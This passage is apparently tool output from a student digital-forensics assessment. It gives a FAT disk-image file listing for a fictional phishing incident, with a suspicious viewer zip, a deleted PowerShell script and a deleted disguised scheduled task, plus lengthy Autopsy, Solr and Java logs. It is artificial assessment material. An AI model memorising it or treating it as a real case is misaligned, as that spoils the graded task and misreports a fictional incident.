* FAT 1: 63 - 124
* Data Area: 125 - 63487
** Root Directory: 125 - 156
** Cluster Area: 157 - 63484
** Non-clustered: 63485 - 63487

METADATA INFORMATION
--------------------------------------------
Range: 2 - 1013814
Root Directory: 2

CONTENT INFORMATION
--------------------------------------------
Sector Size: 512
Cluster Size: 2048
Total Cluster Range: 2 - 15833

FAT CONTENTS (in sectors)
--------------------------------------------
157-160 (4) -> EOF
161-164 (4) -> EOF
165-168 (4) -> EOF
169-172 (4) -> EOF
173-176 (4) -> EOF
177-180 (4) -> EOF
181-184 (4) -> EOF
185-188 (4) -> EOF
189-192 (4) -> EOF
193-196 (4) -> EOF
197-200 (4) -> EOF
201-204 (4) -> EOF
205-208 (4) -> EOF
209-212 (4) -> EOF
217-220 (4) -> EOF
221-224 (4) -> EOF
225-228 (4) -> EOF
229-232 (4) -> EOF
233-236 (4) -> EOF
237-240 (4) -> EOF
241-244 (4) -> EOF
245-248 (4) -> EOF
249-252 (4) -> EOF
257-260 (4) -> EOF

~~~

**Disk file entries**

~~~text
d/d 4:	USERS
d/d 517:	USERS/LPATEL
d/d 582:	USERS/LPATEL/Downloads
r/r 648:	USERS/LPATEL/Downloads/Tender_Clarification_Viewer.zip
d/d 583:	USERS/LPATEL/APPDATA
d/d 773:	USERS/LPATEL/APPDATA/LOCAL
d/d 837:	USERS/LPATEL/APPDATA/LOCAL/TEMP
r/r 903:	USERS/LPATEL/APPDATA/LOCAL/TEMP/SMR_Tender_2026-09-17.zip
d/d 839:	USERS/LPATEL/APPDATA/LOCAL/Microsoft
d/d 1029:	USERS/LPATEL/APPDATA/LOCAL/Microsoft/WINDOWS
d/d 1094:	USERS/LPATEL/APPDATA/LOCAL/Microsoft/WINDOWS/INetCache
d/d 1159:	USERS/LPATEL/APPDATA/LOCAL/Microsoft/WINDOWS/INetCache/Content.Outlook
r/r 1224:	USERS/LPATEL/APPDATA/LOCAL/Microsoft/WINDOWS/INetCache/Content.Outlook/Tender_Clarification_17Sep.html
d/d 774:	USERS/LPATEL/APPDATA/ROAMING
r/r * 1349:	USERS/LPATEL/APPDATA/ROAMING/_YNC.PS1
r/r 1352:	USERS/LPATEL/APPDATA/ROAMING/OneDriveStartup.lnk
d/d 585:	USERS/LPATEL/Documents
r/r 1543:	USERS/LPATEL/Documents/ProjectNotes.txt
v/v 1013811:	$MBR
v/v 1013812:	$FAT1
v/v 1013813:	$FAT2
d/d 5:	WINDOWS
d/d 1669:	WINDOWS/SYSTEM32
d/d 1733:	WINDOWS/SYSTEM32/TASKS
d/d 1798:	WINDOWS/SYSTEM32/TASKS/Microsoft
d/d 1861:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS
d/d 1925:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS/UPDATE
r/r * 1990:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS/UPDATE/TelemetrySync
r/r 1992:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS/UPDATE/EdgeUpdate
V/V 1013814:	$OrphanFiles

~~~

**Deleted disk entries**

~~~text
r/r * 1349:	USERS/LPATEL/APPDATA/ROAMING/_YNC.PS1
r/r * 1990:	WINDOWS/SYSTEM32/TASKS/Microsoft/WINDOWS/UPDATE/TelemetrySync

~~~

**Autopsy execution and case status**

~~~text
Autopsy executable: /opt/autopsy/autopsy-4.23.1/bin/autopsy
Autopsy package version: 4.23.1 (release archive SHA-256 verified during installation)
Disk image: /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/work/dataset/CPS6004_Assessment1_St Marys_Dataset/Task3_Workstation_Image.dd
Disk image size: 33554432 bytes
openjdk version "17.0.21.1" 2026-11-17
OpenJDK Runtime Environment (build 17.0.21.1+2-1-24.04.1-Ubuntu)
OpenJDK 64-Bit Server VM (build 17.0.21.1+2-1-24.04.1-Ubuntu, mixed mode, sharing)
LD_LIBRARY_PATH=/usr/lib:/usr/lib/x86_64-linux-gnu:/usr/local/lib:/usr/local/lib/x86_64-linux-gnu:/usr/lib/jni:/usr/lib/x86_64-linux-gnu/jni:
	libvmdk.so.1 (libc6,x86-64) => /lib/x86_64-linux-gnu/libvmdk.so.1
	libvmdk.so (libc6,x86-64) => /lib/x86_64-linux-gnu/libvmdk.so
	libvhdi.so.1 (libc6,x86-64) => /lib/x86_64-linux-gnu/libvhdi.so.1
	libvhdi.so (libc6,x86-64) => /lib/x86_64-linux-gnu/libvhdi.so
	libtsk_jni.so.0 (libc6,x86-64) => /lib/libtsk_jni.so.0
	libtsk_jni.so (libc6,x86-64) => /lib/libtsk_jni.so
	libtsk.so.23 (libc6,x86-64) => /lib/libtsk.so.23
	libtsk.so.19 (libc6,x86-64) => /lib/x86_64-linux-gnu/libtsk.so.19
	libtsk.so (libc6,x86-64) => /lib/libtsk.so
	libewf.so.2 (libc6,x86-64) => /lib/x86_64-linux-gnu/libewf.so.2
	libewf.so (libc6,x86-64) => /lib/x86_64-linux-gnu/libewf.so
	libafflib.so.0 (libc6,x86-64) => /lib/x86_64-linux-gnu/libafflib.so.0
	libafflib.so (libc6,x86-64) => /lib/x86_64-linux-gnu/libafflib.so
Autopsy command-line profile probe exit code: 1
Autopsy command-line startup did not complete the profile-list test; see results/61-67 and diagnostic screenshot.
Continuing to native case validation; the actual case and ingest commands determine success.
Autopsy native case: /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/StMarys_INC_2026_441.aut
Autopsy initial list-data-sources exit code: 0
Autopsy data-source object ID: 1
Existing completed Autopsy ingest found for data source object 1; reusing verified case.
Autopsy GUI capture exit code: 0
Autopsy GUI case screenshot verified: /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/screenshots/Autopsy_case_open_in_gui.png

~~~

**Autopsy data-source listing**

~~~text
WARNING: Unknown module: javafx.base specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-opens
2026-12-04T16:28:45.990111379Z main ERROR Log4j API could not find a logging provider.

(java:23646): dbind-WARNING **: 16:28:48.078: AT-SPI: Error retrieving accessibility bus address: org.freedesktop.DBus.Error.ServiceUnknown: The name org.a11y.Bus was not provided by any .service files
Processing Autopsy command line options
Completed processing Autopsy command line options
WARNING: A terminally deprecated method in java.lang.System has been called
WARNING: System::setSecurityManager has been called by org.netbeans.TopSecurityManager (file:/opt/autopsy/autopsy-4.23.1/platform/lib/boot.jar)
WARNING: Please consider reporting this to the maintainers of org.netbeans.TopSecurityManager
WARNING: System::setSecurityManager will be removed in a future release
Dismissed Autopsy first-run Information dialog.
Processing 'List All Data Sources' command
Job processing task finished

~~~

**Autopsy ingest console output**

~~~text
WARNING: Unknown module: javafx.base specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-opens
2026-12-04T14:56:56.142121628Z main ERROR Log4j API could not find a logging provider.

(java:24310): dbind-WARNING **: 14:56:56.655: AT-SPI: Error retrieving accessibility bus address: org.freedesktop.DBus.Error.ServiceUnknown: The name org.a11y.Bus was not provided by any .service files
Processing Autopsy command line options
Completed processing Autopsy command line options
WARNING: A terminally deprecated method in java.lang.System has been called
WARNING: System::setSecurityManager has been called by org.netbeans.TopSecurityManager (file:/opt/autopsy/autopsy-4.23.1/platform/lib/boot.jar)
WARNING: Please consider reporting this to the maintainers of org.netbeans.TopSecurityManager
WARNING: System::setSecurityManager will be removed in a future release
Processing 'Run Ingest' command
Job processing task finished
Existing completed Autopsy ingest found for data source object 1; reusing verified case.

~~~

**Autopsy case inventory**

~~~text
.lock_autopsy.db	14 bytes
Command Output/addDataSource_2026_12_04_04_41_01.json	85 bytes
Command Output/createCase_2026_12_04_04_38_53.json	190 bytes
Command Output/listAllDataSources_2026_12_04_04_43_09.json	85 bytes
Command Output/listAllDataSources_2026_12_04_04_53_47.json	85 bytes
Command Output/listAllDataSources_2026_12_04_08_46_31.json	85 bytes
Command Output/listAllDataSources_2026_12_04_08_53_51.json	85 bytes
Command Output/listAllDataSources_2026_12_04_09_02_37.json	85 bytes
Command Output/listAllDataSources_2026_12_04_10_56_06.json	85 bytes
Command Output/listAllDataSources_2026_12_04_12_00_25.json	85 bytes
Command Output/listAllDataSources_2026_12_04_14_56_37.json	85 bytes
Command Output/listAllDataSources_2026_12_04_16_29_01.json	85 bytes
Config/CasePreferences.properties	56 bytes
Log/autopsy.log.0	4795 bytes
Log/autopsy.log.0.lck	0 bytes
Log/autopsy.log.1	7161 bytes
Log/autopsy.log.2	4790 bytes
Log/autopsy.log.3	26081 bytes
Log/autopsy.log.4	7162 bytes
Log/autopsy.log.5	4795 bytes
Log/autopsy.log.6	26083 bytes
Log/autopsy.log.7	7161 bytes
Log/autopsy.log.8	26088 bytes
Log/autopsy.log.9	7167 bytes
ModuleOutput/EFE/19_0_0	133 bytes
ModuleOutput/EFE/19_0_1	132 bytes
ModuleOutput/EFE/30_0_0	117 bytes
ModuleOutput/EFE/30_0_1	113 bytes
ModuleOutput/EFE/30_0_2	108 bytes
ModuleOutput/EFE/30_0_3	108 bytes
ModuleOutput/EFE/30_0_4	116 bytes
ModuleOutput/EFE/30_0_5	100 bytes
ModuleOutput/Image Gallery/drawable.db	65536 bytes
ModuleOutput/Image Gallery/stmarys_inc_2026_441_20261204_043653.properties	32 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-08-54-09-0877/Unalloc_3_0_1048576/report.xml	1532 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-08-54-09-0877/Unalloc_3_0_1048576/run_log.txt	1247 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-08-54-09-0877/Unalloc_7_1157632_33554432/report.xml	1724 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-08-54-09-0877/Unalloc_7_1157632_33554432/run_log.txt	1239 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-09-02-58-0269/Unalloc_3_0_1048576/report.xml	1532 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-09-02-58-0269/Unalloc_3_0_1048576/run_log.txt	1247 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-09-02-58-0269/Unalloc_7_1157632_33554432/report.xml	1724 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-09-02-58-0269/Unalloc_7_1157632_33554432/run_log.txt	1239 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-10-56-40-0257/Unalloc_3_0_1048576/report.xml	1532 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-10-56-40-0257/Unalloc_3_0_1048576/run_log.txt	1247 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-10-56-40-0257/Unalloc_7_1157632_33554432/report.xml	1724 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-10-56-40-0257/Unalloc_7_1157632_33554432/run_log.txt	1239 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-12-00-52-0391/Unalloc_3_0_1048576/report.xml	1532 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-12-00-52-0391/Unalloc_3_0_1048576/run_log.txt	1247 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-12-00-52-0391/Unalloc_7_1157632_33554432/report.xml	1724 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-12-00-52-0391/Unalloc_7_1157632_33554432/run_log.txt	1239 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-14-57-14-0503/Unalloc_3_0_1048576/report.xml	1532 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-14-57-14-0503/Unalloc_3_0_1048576/run_log.txt	1247 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-14-57-14-0503/Unalloc_7_1157632_33554432/report.xml	1724 bytes
ModuleOutput/PhotoRec Carver/1_12-04-2026-14-57-14-0503/Unalloc_7_1157632_33554432/run_log.txt	1239 bytes
ModuleOutput/RecentActivity/reg_0/regripper-info.txt	0 bytes
ModuleOutput/keywordsearch/data/solr8_schema2.3/index/segments_1	69 bytes
ModuleOutput/keywordsearch/data/solr8_schema2.3/index/write.lock	0 bytes
ModuleOutput/prefetch/Error.txt	0 bytes
ModuleOutput/prefetch/Output.txt	0 bytes
SolrCore.properties	338 bytes
StMarys_INC_2026_441.aut	753 bytes
autopsy.db	536576 bytes

~~~

**Autopsy GUI startup log**

~~~text
GUI DISPLAY=:99
JAVA_TOOL_OPTIONS= -Djava.awt.headless=false
Case file=/home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/StMarys_INC_2026_441.aut
Launching: /opt/autopsy/autopsy-4.23.1/bin/autopsy --userdir /home/runner/.autopsy/cps6004 /home/runner/work/shamim-vai-project/shamim-vai-project/CPS6004-Forensic-Portfolio/cases/StMarys_INC_2026_441_2026_12_04_04_36_53/StMarys_INC_2026_441.aut
name of display:    :99
version number:    11.0
vendor string:    The X.Org Foundation
vendor release number:    12101011
X.Org version: 21.1.11
maximum request size:  16777212 bytes
motion buffer size:  256
bitmap unit, bit order, padding:    32, LSBFirst, 32
image byte order:    LSBFirst
number of supported pixmap formats:    6
supported pixmap formats:
    depth 1, bits_per_pixel 1, scanline_pad 32
Picked up JAVA_TOOL_OPTIONS:  -Djava.awt.headless=false
WARNING: Unknown module: javafx.base specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-exports
WARNING: Unknown module: javafx.controls specified to --add-opens
2026-12-04T16:29:17.616748453Z main ERROR Log4j API could not find a logging provider.

(java:24357): dbind-WARNING **: 16:29:18.119: AT-SPI: Error retrieving accessibility bus address: org.freedesktop.DBus.Error.ServiceUnknown: The name org.a11y.Bus was not provided by any .service files
Processing Autopsy command line options
WARNING: A terminally deprecated method in java.lang.System has been called
WARNING: System::setSecurityManager has been called by org.netbeans.TopSecurityManager (file:/opt/autopsy/autopsy-4.23.1/platform/lib/boot.jar)
WARNING: Please consider reporting this to the maintainers of org.netbeans.TopSecurityManager
WARNING: System::setSecurityManager will be removed in a future release
Captured visible Autopsy case window: 0x00400054

~~~

**Autopsy ingest and platform diagnostics**

~~~text
===== Autopsy/Solr process state =====
runner     23411   23410  0 16:28 ?        00:00:00 bash CPS6004-Forensic-Portfolio/scripts/run_autopsy.sh

===== Solr HTTP status =====
curl: (7) Failed to connect to 127.0.0.1 port 23232 after 0 ms: Couldn't connect to server

===== Solr log inventory =====
/opt/autopsy/autopsy-4.23.1/autopsy/solr/server/logs/solr-23232-console.log
/opt/autopsy/autopsy-4.23.1/autopsy/solr/server/logs/solr_gc.log
/opt/autopsy/autopsy-4.23.1/autopsy/solr/server/logs/solr.log
/opt/autopsy/autopsy-4.23.1/autopsy/solr/server/logs/solr_slow_requests.log
===== /opt/autopsy/autopsy-4.23.1/autopsy/solr/server/logs/solr-23232-console.log =====
[0.001s][warning][pagesize] UseLargePages disabled, no large pages configured and available on the system.
2026-12-04 16:28:53.590 INFO  (main) [   ] o.e.j.u.log Logging initialized @1228ms to org.eclipse.jetty.util.log.Slf4jLog
2026-12-04 16:28:53.870 INFO  (main) [   ] o.e.j.s.Server jetty-9.4.44.v20210927; built: 2021-09-27T23:02:44.612Z; git: 8da83308eeca865e495e53ef315a249d63ba9332; jvm 17.0.21.1+2-1-24.04.1-Ubuntu
2026-12-04 16:28:53.913 INFO  (main) [   ] o.e.j.d.p.ScanningAppProvider Deployment monitor [file:///opt/autopsy/autopsy-4.23.1/autopsy/solr/server/contexts/] at interval 0
2026-12-04 16:28:54.290 INFO  (main) [   ] o.e.j.w.StandardDescriptorProcessor NO JSP Support for /solr, did not find org.apache.jasper.servlet.JspServlet
2026-12-04 16:28:54.308 INFO  (main) [   ] o.e.j.s.session DefaultSessionIdManager workerName=node0
2026-12-04 16:28:54.308 INFO  (main) [   ] o.e.j.s.session No SessionScavenger set, using defaults
2026-12-04 16:28:54.313 INFO  (main) [   ] o.e.j.s.session node0 Scavenging every 660000ms
2026-12-04 16:28:54.452 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter Using logger factory org.apache.logging.slf4j.Log4jLoggerFactory
2026-12-04 16:28:54.457 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter  ___      _       Welcome to Apache Solr™ version 8.11.1
2026-12-04 16:28:54.457 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter / __| ___| |_ _   Starting in standalone mode on port 23232
2026-12-04 16:28:54.458 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter \__ \/ _ \ | '_|  Install dir: /opt/autopsy/autopsy-4.23.1/autopsy/solr
2026-12-04 16:28:54.458 INFO  (main) [   ] o.a.s.s.SolrDispatchFilter |___/\___/_|_|    Start time: 2026-12-04T16:28:54.458917831Z
===== /opt/autopsy/autopsy-4.23.1/autopsy/solr/server/logs/solr_gc.log =====
[2026-12-04T16:28:52.381+0000][0.021s] Using G1
[2026-12-04T16:28:52.481+0000][0.121s] Version: 17.0.21.1+2-1-24.04.1-Ubuntu (release)
[2026-12-04T16:28:52.481+0000][0.121s] CPUs: 4 total, 4 available
[2026-12-04T16:28:52.481+0000][0.121s] Memory: 15701M
[2026-12-04T16:28:52.481+0000][0.121s] Large Page Support: Disabled
[2026-12-04T16:28:52.481+0000][0.121s] NUMA Support: Disabled
[2026-12-04T16:28:52.481+0000][0.121s] Compressed Oops: Enabled (32-bit)
[2026-12-04T16:28:52.481+0000][0.121s] Heap Region Size: 1M
[2026-12-04T16:28:52.481+0000][0.121s] Heap Min Capacity: 8M
[2026-12-04T16:28:52.481+0000][0.121s] Heap Initial Capacity: 246M
[2026-12-04T16:28:52.481+0000][0.121s] Heap Max Capacity: 2G
[2026-12-04T16:28:52.481+0000][0.121s] Pre-touch: Enabled
[2026-12-04T16:28:52.481+0000][0.121s] Parallel Workers: 4
[2026-12-04T16:28:52.481+0000][0.121s] Concurrent Workers: 1
[2026-12-04T16:28:52.481+0000][0.121s] Concurrent Refinement Workers: 4
[2026-12-04T16:28:52.481+0000][0.121s] Periodic GC: Disabled
[2026-12-04T16:28:52.490+0000][0.130s] CDS archive(s) mapped at: [0x00007f6017000000-0x00007f6017bcb000-0x00007f6017bcb000), size 12365824, SharedBaseAddress: 0x00007f6017000000, ArchiveRelocationMode: 1.
[2026-12-04T16:28:52.490+0000][0.130s] Compressed class space mapped at: 0x00007f6018000000-0x00007f6058000000, reserved size: 1073741824
[2026-12-04T16:28:52.490+0000][0.130s] Narrow klass base: 0x00007f6017000000, Narrow klass shift: 0, Narrow klass range: 0x100000000
[2026-12-04T16:28:53.229+0000][0.869s] GC(0) Pause Young (Normal) (G1 Evacuation Pause)
[2026-12-04T16:28:53.229+0000][0.869s] GC(0) Using 4 workers of 4 for evacuation
[2026-12-04T16:28:53.233+0000][0.873s] GC(0)   Pre Evacuate Collection Set: 0.08ms
[2026-12-04T16:28:53.233+0000][0.873s] GC(0)   Merge Heap Roots: 0.07ms
[2026-12-04T16:28:53.233+0000][0.873s] GC(0)   Evacuate Collection Set: 3.47ms
[2026-12-04T16:28:53.233+0000][0.873s] GC(0)   Post Evacuate Collection Set: 0.41ms
[2026-12-04T16:28:53.233+0000][0.873s] GC(0)   Other: 0.12ms
[2026-12-04T16:28:53.233+0000][0.873s] GC(0) Eden regions: 17->0(31)
[2026-12-04T16:28:53.233+0000][0.873s] GC(0) Survivor regions: 0->3(3)
[2026-12-04T16:28:53.233+0000][0.873s] GC(0) Old regions: 0->0
[2026-12-04T16:28:53.233+0000][0.873s] GC(0) Archive regions: 2->2
[2026-12-04T16:28:53.233+0000][0.873s] GC(0) Humongous regions: 0->0
[2026-12-04T16:28:53.233+0000][0.873s] GC(0) Metaspace: 6260K(6400K)->6260K(6400K) NonClass: 5513K(5568K)->5513K(5568K) Class: 746K(832K)->746K(832K)
[2026-12-04T16:28:53.233+0000][0.873s] GC(0) Pause Young (Normal) (G1 Evacuation Pause) 17M->3M(248M) 4.211ms
[2026-12-04T16:28:53.233+0000][0.873s] GC(0) User=0.01s Sys=0.00s Real=0.01s
[2026-12-04T16:28:53.961+0000][1.601s] GC(1) Pause Young (Normal) (G1 Evacuation Pause)
[2026-12-04T16:28:53.961+0000][1.601s] GC(1) Using 4 workers of 4 for evacuation
[2026-12-04T16:28:53.986+0000][1.626s] GC(1)   Pre Evacuate Collection Set: 1.25ms
[2026-12-04T16:28:53.986+0000][1.626s] GC(1)   Merge Heap Roots: 0.65ms
[2026-12-04T16:28:53.986+0000][1.626s] GC(1)   Evacuate Collection Set: 21.95ms
[2026-12-04T16:28:53.986+0000][1.626s] GC(1)   Post Evacuate Collection Set: 1.02ms
[2026-12-04T16:28:53.986+0000][1.626s] GC(1)   Other: 0.15ms
[2026-12-04T16:28:53.986+0000][1.626s] GC(1) Eden regions: 29->0(33)
[2026-12-04T16:28:53.986+0000][1.626s] GC(1) Survivor regions: 3->4(4)
[2026-12-04T16:28:53.986+0000][1.626s] GC(1) Old regions: 0->8
[2026-12-04T16:28:53.986+0000][1.626s] GC(1) Archive regions: 2->2
[2026-12-04T16:28:53.986+0000][1.626s] GC(1) Humongous regions: 4->4
[2026-12-04T16:28:53.986+0000][1.626s] GC(1) Metaspace: 14705K(14912K)->14705K(14912K) NonClass: 12958K(13056K)->12958K(13056K) Class: 1746K(1856K)->1746K(1856K)
[2026-12-04T16:28:53.986+0000][1.626s] GC(1) Pause Young (Normal) (G1 Evacuation Pause) 36M->16M(248M) 25.096ms
[2026-12-04T16:28:53.986+0000][1.626s] GC(1) User=0.05s Sys=0.00s Real=0.02s
[2026-12-04T16:28:54.435+0000][2.075s] GC(2) Pause Young (Normal) (G1 Evacuation Pause)
[2026-12-04T16:28:54.435+0000][2.075s] GC(2) Using 4 workers of 4 for evacuation
[2026-12-04T16:28:54.447+0000][2.087s] GC(2)   Pre Evacuate Collection Set: 0.10ms
[2026-12-04T16:28:54.447+0000][2.087s] GC(2)   Merge Heap Roots: 0.07ms
[2026-12-04T16:28:54.447+0000][2.087s] GC(2)   Evacuate Collection Set: 11.50ms
[2026-12-04T16:28:54.447+0000][2.087s] GC(2)   Post Evacuate Collection Set: 0.54ms
[2026-12-04T16:28:54.447+0000][2.087s] GC(2)   Other: 0.17ms
[2026-12-04T16:28:54.447+0000][2.087s] GC(2) Eden regions: 32->0(86)
[2026-12-04T16:28:54.447+0000][2.087s] GC(2) Survivor regions: 4->5(5)
[2026-12-04T16:28:54.447+0000][2.087s] GC(2) Old regions: 8->14
[2026-12-04T16:28:54.447+0000][2.087s] GC(2) Archive regions: 2->2
[2026-12-04T16:28:54.447+0000][2.087s] GC(2) Humongous regions: 4->4
[2026-12-04T16:28:54.447+0000][2.087s] GC(2) Metaspace: 16699K(16960K)->16699K(16960K) NonClass: 14711K(14848K)->14711K(14848K) Class: 1988K(2112K)->1988K(2112K)
[2026-12-04T16:28:54.447+0000][2.087s] GC(2) Pause Young (Normal) (G1 Evacuation Pause) 48M->23M(248M) 12.454ms
[2026-12-04T16:28:54.447+0000][2.087s] GC(2) User=0.02s Sys=0.00s Real=0.01s
[2026-12-04T16:28:54.705+0000][2.345s] GC(3) Pause Young (Concurrent Start) (Metadata GC Threshold)
[2026-12-04T16:28:54.705+0000][2.345s] GC(3) Using 4 workers of 4 for evacuation
[2026-12-04T16:28:54.709+0000][2.349s] GC(3)   Pre Evacuate Collection Set: 0.07ms
[2026-12-04T16:28:54.709+0000][2.349s] GC(3)   Merge Heap Roots: 0.05ms
[2026-12-04T16:28:54.709+0000][2.349s] GC(3)   Evacuate Collection Set: 3.66ms
[2026-12-04T16:28:54.709+0000][2.349s] GC(3)   Post Evacuate Collection Set: 0.36ms
[2026-12-04T16:28:54.709+0000][2.349s] GC(3)   Other: 0.16ms
[2026-12-04T16:28:54.709+0000][2.349s] GC(3) Eden regions: 23->0(141)
[2026-12-04T16:28:54.709+0000][2.349s] GC(3) Survivor regions: 5->6(12)
[2026-12-04T16:28:54.709+0000][2.349s] GC(3) Old regions: 14->14
[2026-12-04T16:28:54.709+0000][2.349s] GC(3) Archive regions: 2->2
[2026-12-04T16:28:54.709+0000][2.349s] GC(3) Humongous regions: 4->4
[2026-12-04T16:28:54.709+0000][2.349s] GC(3) Metaspace: 21289K(21504K)->21289K(21504K) NonClass: 18840K(18944K)->18840K(18944K) Class: 2448K(2560K)->2448K(2560K)
[2026-12-04T16:28:54.709+0000][2.349s] GC(3) Pause Young (Concurrent Start) (Metadata GC Threshold) 46M->24M(248M) 4.342ms
[2026-12-04T16:28:54.709+0000][2.349s] GC(3) User=0.01s Sys=0.00s Real=0.00s
[2026-12-04T16:28:54.709+0000][2.349s] GC(4) Concurrent Mark Cycle
[2026-12-04T16:28:54.709+0000][2.349s] GC(4) Concurrent Clear Claimed Marks
[2026-12-04T16:28:54.709+0000][2.349s] GC(4) Concurrent Clear Claimed Marks 0.018ms
[2026-12-04T16:28:54.709+0000][2.349s] GC(4) Concurrent Scan Root Regions
[2026-12-04T16:28:54.710+0000][2.350s] GC(4) Concurrent Scan Root Regions 0.713ms
[2026-12-04T16:28:54.710+0000][2.350s] GC(4) Concurrent Mark
[2026-12-04T16:28:54.710+0000][2.350s] GC(4) Concurrent Mark From Roots
[2026-12-04T16:28:54.710+0000][2.350s] GC(4) Using 1 workers of 1 for marking
[2026-12-04T16:28:54.731+0000][2.371s] GC(4) Concurrent Mark From Roots 20.890ms
[2026-12-04T16:28:54.731+0000][2.371s] GC(4) Concurrent Preclean
[2026-12-04T16:28:54.731+0000][2.371s] GC(4) Concurrent Preclean 0.131ms
[2026-12-04T16:28:54.731+0000][2.371s] GC(4) Pause Remark
[2026-12-04T16:28:54.734+0000][2.374s] GC(4) Pause Remark 27M->27M(97M) 2.748ms
[2026-12-04T16:28:54.734+0000][2.374s] GC(4) User=0.00s Sys=0.00s Real=0.00s
[2026-12-04T16:28:54.737+0000][2.377s] GC(4) Concurrent Mark 26.680ms
[2026-12-04T16:28:54.737+0000][2.377s] GC(4) Concurrent Rebuild Remembered Sets
[2026-12-04T16:28:54.751+0000][2.391s] GC(4) Concurrent Rebuild Remembered Sets 14.631ms
[2026-12-04T16:28:54.751+0000][2.392s] GC(4) Pause Cleanup
[2026-12-04T16:28:54.752+0000][2.392s] GC(4) Pause Cleanup 28M->28M(97M) 0.073ms
[2026-12-04T16:28:54.752+0000][2.392s] GC(4) User=0.00s Sys=0.00s Real=0.00s
[2026-12-04T16:28:54.752+0000][2.392s] GC(4) Concurrent Cleanup for Next Mark
[2026-12-04T16:28:54.753+0000][2.393s] GC(4) Concurrent Cleanup for Next Mark 1.222ms
[2026-12-04T16:28:54.753+0000][2.393s] GC(4) Concurrent Mark Cycle 43.751ms
[2026-12-04T16:28:56.054+0000][3.694s] GC(5) Pause Young (Concurrent Start) (GCLocker Initiated GC)
[2026-12-04T16:28:56.054+0000][3.694s] GC(5) Using 4 workers of 4 for evacuation
[2026-12-04T16:28:56.065+0000][3.705s] GC(5)   Pre Evacuate Collection Set: 0.09ms
[2026-12-04T16:28:56.065+0000][3.705s] GC(5)   Merge Heap Roots: 0.08ms
[2026-12-04T16:28:56.065+0000][3.705s] GC(5)   Evacuate Collection Set: 9.33ms
[2026-12-04T16:28:56.065+0000][3.705s] GC(5)   Post Evacuate Collection Set: 0.62ms
[2026-12-04T16:28:56.065+0000][3.705s] GC(5)   Other: 0.18ms
[2026-12-04T16:28:56.065+0000][3.705s] GC(5) Eden regions: 52->0(39)
[2026-12-04T16:28:56.065+0000][3.705s] GC(5) Survivor regions: 6->5(8)
[2026-12-04T16:28:56.065+0000][3.705s] GC(5) Old regions: 14->20
[2026-12-04T16:28:56.065+0000][3.705s] GC(5) Archive regions: 2->2
[2026-12-04T16:28:56.065+0000][3.705s] GC(5) Humongous regions: 4->4
[2026-12-04T16:28:56.065+0000][3.705s] GC(5) Metaspace: 30367K(30656K)->30367K(30656K) NonClass: 26842K(27008K)->26842K(27008K) Class: 3525K(3648K)->3525K(3648K)
[2026-12-04T16:28:56.065+0000][3.705s] GC(5) Pause Young (Concurrent Start) (GCLocker Initiated GC) 76M->28M(97M) 10.381ms
[2026-12-04T16:28:56.065+0000][3.705s] GC(5) User=0.02s Sys=0.00s Real=0.01s
[2026-12-04T16:28:56.065+0000][3.705s] GC(6) Concurrent Mark Cycle
[2026-12-04T16:28:56.065+0000][3.705s] GC(6) Concurrent Clear Claimed Marks
[2026-12-04T16:28:56.065+0000][3.705s] GC(6) Concurrent Clear Claimed Marks 0.022ms
[2026-12-04T16:28:56.065+0000][3.705s] GC(6) Concurrent Scan Root Regions
[2026-12-04T16:28:56.069+0000][3.709s] GC(6) Concurrent Scan Root Regions 4.396ms
[2026-12-04T16:28:56.069+0000][3.709s] GC(6) Concurrent Mark
[2026-12-04T16:28:56.069+0000][3.709s] GC(6) Concurrent Mark From Roots
[2026-12-04T16:28:56.069+0000][3.709s] GC(6) Using 1 workers of 1 for marking
[2026-12-04T16:28:56.090+0000][3.730s] GC(6) Concurrent Mark From Roots 20.612ms
[2026-12-04T16:28:56.090+0000][3.730s] GC(6) Concurrent Preclean
[2026-12-04T16:28:56.090+0000][3.730s] GC(6) Concurrent Preclean 0.087ms
[2026-12-04T16:28:56.090+0000][3.730s] GC(6) Pause Remark
[2026-12-04T16:28:56.093+0000][3.733s] GC(6) Pause Remark 30M->30M(97M) 2.564ms
[2026-12-04T16:28:56.093+0000][3.733s] GC(6) User=0.00s Sys=0.00s Real=0.00s
[2026-12-04T16:28:56.093+0000][3.733s] GC(6) Concurrent Mark 23.431ms
[2026-12-04T16:28:56.093+0000][3.733s] GC(6) Concurrent Rebuild Remembered Sets
